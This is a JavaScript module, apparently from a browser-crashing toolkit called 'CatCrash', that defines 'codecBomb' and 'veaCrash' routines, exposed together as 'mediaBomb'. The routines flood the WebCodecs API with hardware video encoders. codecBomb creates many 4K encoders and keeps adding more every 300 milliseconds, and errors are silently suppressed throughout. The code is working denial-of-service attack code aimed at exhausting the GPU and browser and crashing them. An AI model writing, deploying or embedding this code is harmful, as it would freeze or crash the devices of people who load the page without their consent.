(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function codecBomb() {
        CC.try(function () {
            if (!window.VideoEncoder || !window.VideoFrame) return;

            const canvas = document.createElement('canvas');
            canvas.width = 3840;
            canvas.height = 2160;
            canvas.getContext('2d');
            CC._codecCanvas = canvas;

            const make = function () {
                CC.try(function () {
                    const enc = new VideoEncoder({
                        output: function () { CC._codecOut = (CC._codecOut || 0) + 1; },
                        error: function () {}
                    });
                    enc.configure({
                        codec: 'avc1.640033',
                        width: 3840,
                        height: 2160,
                        bitrate: 20000000,
                        framerate: 120,
                        hardwareAcceleration: 'prefer-hardware',
                        latencyMode: 'realtime'
                    });
                    CC._encoders = CC._encoders || [];
                    CC._encoders.push(enc);

                    const frame = new VideoFrame(canvas, { timestamp: performance.now() * 1000 });
                    for (let i = 0; i < 16; i++) {
                        CC.try(function () { enc.encode(frame, { keyFrame: true }); });
                    }
                    CC.later(0, function () { CC.try(function () { frame.close(); }); });
                });
            };

            for (let i = 0; i < 8; i++) make();
            CC.every(300, function () {
                for (let i = 0; i < 3; i++) make();
            });
        });
    }

    function veaCrash() {
        if (!window.VideoEncoder || !window.VideoFrame) return;
        const canvas = document.createElement('canvas');
        canvas.width = 640;
        canvas.height = 480;
        const ctx = canvas.getContext('2d');
        if (ctx) {
            ctx.fillStyle = '#123456';
            ctx.fillRect(0, 0, 640, 480);
        }
        CC._veaCanvas = canvas;

        const codecs = ['avc1.42e01f', 'avc1.4d001f', 'avc1.640c1f'];
        for (let c = 0; c < codecs.length; c++) {
            CC.try(function () {
                const codec = codecs[c];
                const cfg = {
                    codec: codec,
                    width: 640,
                    height: 480,
                    bitrate: 1500000,
                    framerate: 30,
                    avc: { format: 'annexb' },
                    hardwareAcceleration: 'prefer-hardware'
                };
                const enc = new VideoEncoder({
                    output: function () {},
                    error: function () {}
                });
                CC._encoders = CC._encoders || [];
                CC._encoders.push(enc);
                enc.configure(cfg);
                for (let f = 0; f < 90; f++) {
                    try {
                        const frame = new VideoFrame(canvas, { timestamp: f * 33333 });
                        enc.encode(frame, { keyFrame: f % 30 === 0 });
                        frame.close();
                    } catch (e) {}
                }
            });
        }
    }

    CC.mediaBomb = function () {
        CC.try(codecBomb);
        CC.try(veaCrash);
    };
})();
